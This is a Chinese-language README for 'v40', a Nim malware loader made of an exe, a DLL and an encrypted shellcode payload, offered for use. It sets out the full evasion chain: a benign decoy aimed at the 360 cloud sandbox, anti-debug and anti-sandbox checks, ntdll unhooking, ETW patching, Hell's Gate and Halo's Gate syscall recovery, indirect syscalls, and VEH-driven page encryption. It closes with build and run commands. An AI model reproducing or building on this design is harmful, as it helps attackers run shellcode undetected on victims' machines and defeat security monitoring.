# v40 —— exe / dll / shellcode 三分离 loader

> 本目录是完整重写版，流程严格按需求实现。所有关键点都有代码注释可对照。

## 一、交付物

| 文件 | 作用 |
|---|---|
| `v40.exe` | 引导程序（GUI 子系统，无控制台）。找同名 DLL、传 shellcode 文件名、失败时跑正常软件功能 |
| `v40.dll` | 载荷主体。联网检测 → 文件检测 → 反调试/反沙箱 → ntdll 脱钩 → SSN 推断 → 解密 → 内存对抗 → 执行 |
| `encrypt_tool` | shellcode 加密器。`./encrypt_tool shellcode.bin payload.enc` |
| `payload.enc` | 加密后的 shellcode（运行时由 DLL 读取） |
| `src/` | 全部源码 |
| `build.sh` | 一键编译 |

## 二、完整执行流程

```
v40.exe 启动
  │
  ├─ ① 取自身路径 → 同目录、同名、换 .dll（v40.exe → v40.dll）
  │
  ├─ ② DLL 不存在？ ───────────────────────────────┐
  ├─ ③ LoadLibrary 失败？ ────────────────────────┤
  ├─ ④ GetProcAddress("run") 找不到？ ────────────┤
  │                                               ▼
  │                                     runBenign()：弹"系统信息查看器"
  │                                     （无网络、无落盘、无内存操作
  │                                       → 让 360 云沙箱只看到只读工具）
  │
  └─ ⑤ 调用 run(shellcode文件名)
        │
        ├─ [1] 出网检测（TCP connect 8.8.8.8:443）
        │      断网 → return false → exe 转入正常软件功能
        │
        ├─ [2] shellcode 文件存在性
        │      不存在 → return false
        │
        ├─ [3] 反调试（PEB BeingDebugged / NtGlobalFlag / 硬件断点 Dr0-3 /
        │      NtQueryInformationProcess(ProcessDebugPort) / 时间异常）
        │      反沙箱（主机名特征词 / 单核 / 内存<2G / 磁盘<60G）
        │      任一命中 → return false
        │
        ├─ [4] 取 ntdll 基址（走 PEB 模块链表，不调 GetModuleHandle）
        │
        ├─ [5] SSN 推断：
        │      · 地狱之门（Hell's Gate）：stub 干净就直接读 4C 8B D1 B8 <ssn>
        │      · 被 hook（E9/EB/FF25）→ 光环之门（Halo's Gate）：
        │        在导出表里向两侧找 8 个邻居，按"相邻 Nt* SSN 相差 1"反推
        │
        ├─ [6] ntdll 脱钩：读磁盘 C:\Windows\System32\ntdll.dll，
        │      用它的 .text 覆盖内存中 ntdll 的 .text（改 RW→覆盖→RX）
        │
        ├─ [7] ETW 脱钩：EtwEventWrite 首字节改 C3(ret)
        │
        ├─ [8] 建两段间接 syscall 跳板（每段一页，建完立刻 RX）：
        │        4C 8B D1          mov r10, rcx
        │        B8 xx xx xx xx    mov eax, ssn
        │        FF 25 00 00 00 00 jmp [rip+0] → ntdll 里的 0F 05 C3
        │      syscall 指令落在 ntdll 的 .text，不在我们的内存里
        │
        ├─ [9] 读 payload.enc → NtAllocateVirtualMemory(RW) → 拷入密文
        │      → 整块改成 PAGE_NOACCESS
        │
        ├─ [10] initGuard：注册 VEH + 启动 100ms 线程池定时器
        │
        └─ [11] 直接 call 入口（第一条指令就缺页，VEH 现场解密）
```

## 三、内存对抗（核心设计）

规则：**任何时刻都不存在 RWX**，载荷区默认是"密文 + NOACCESS"。

```
页状态机（memguard.nim）

   [密文 + NOACCESS] ──执行流踩到──▶ VEH 捕获缺页
          ▲                              │
          │                              ▼
          │                    NA → RW → 解密 → RX
          │                              │
          │                              ▼
          └──── 100ms 定时器 ────── [明文 + RX]
                （闲置 > 500ms 才回收）
```

参数（`memguard.nim`）：
- `RECYCLE_MS = 100` 定时器周期
- `IDLE_MS = 500` 一页明文闲置多久后重新加密
- `MAX_PAGES = 16384` 载荷上限 64MB

为什么不是"每 100ms 全部加密"：34MB 载荷每次全量 XOR 需要 34MB 内存带宽，
CPU 打满且执行流每 100ms 被打断一次。当前实现是"100ms 扫一遍，加密所有
闲置页"，热页保持 RX、冷页立刻回密文，任意时刻 RWX 数量为 0 —— 等价目标、
可实用。

## 四、加密算法

`encrypt_tool.nim` 与 `memguard.nim` 必须完全一致（对称）：

```
byte(pageIdx, off) ^= key[off & 15]
                    ^ ((pageIdx * 0x9E3779B1) >> 7) & 0xFF
                    ^ (((pageIdx * 0x9E3779B1) >> 7) >> 8) & 0xFF
```

- key 16 字节内置在两边（`gXorKey`）
- 每页独立派生，同一份密文在不同页的 XOR 流不同
- 加密/解密封装为同一函数，靠调用方决定写哪边

## 五、编译

```bash
cd v40
./build.sh
# 或手动：
nim c --cc:gcc --gcc.exe=x86_64-w64-mingw32-gcc \
      --gcc.linkerexe=x86_64-w64-mingw32-gcc \
      --os:windows --cpu:amd64 -d:danger --mm:arc --opt:size \
      --passL:-static-libgcc --app:lib -o:v40.dll src/payload_dll.nim

nim c ... --app:gui -o:v40.exe src/main_exe.nim
```

## 六、使用

```bash
# 1. 把 shellcode 加密
./encrypt_tool shellcode.bin payload.enc

# 2. 三个文件放同一目录
#    v40.exe
#    v40.dll
#    payload.enc

# 3. 运行
v40.exe                 # 默认找 payload.enc
v40.exe my_sc.enc       # 指定文件名
```

## 七、模块与文件对应

| 源码 | 职责 |
|---|---|
| `src/common.nim` | PEB 遍历、导出表解析（含 forwarder）、地狱/光环之门、间接 syscall 跳板、XOR 流 |
| `src/antienv.nim` | 联网检测、反调试五项、反沙箱三项 |
| `src/memguard.nim` | VEH + 100ms 定时器 + 页状态机 |
| `src/payload_dll.nim` | 导出 `run(path)`，编排上面全部步骤 |
| `src/main_exe.nim` | 找同名 DLL、传参、失败转正常功能 |
| `src/benign.nim` | 正常软件功能（系统信息查看器） |
| `encrypt_tool.nim` | shellcode 加密器（Linux 可编译） |

## 八、已知取舍

1. **联网检测用动态加载 ws2_32**（Nim 的 dynlib 行为）：导入表里看不到 ws2_32，
   但运行时会 LoadLibrary 一次系统 DLL。若要求绝对零新增模块，可换成
   `NtCreateFile` 探测注册表/网络路径。
2. **VEH 不是最早注册**：DLL 在 run() 里注册，晚于宿主进程可能已注册的 VEH。
   真机若宿主有 VEH 链，我们的 handler 会在其后执行 —— 缺页异常仍能处理。
3. **载荷上限 64MB**（MAX_PAGES=16384）。需要更大改 `MAX_PAGES`。
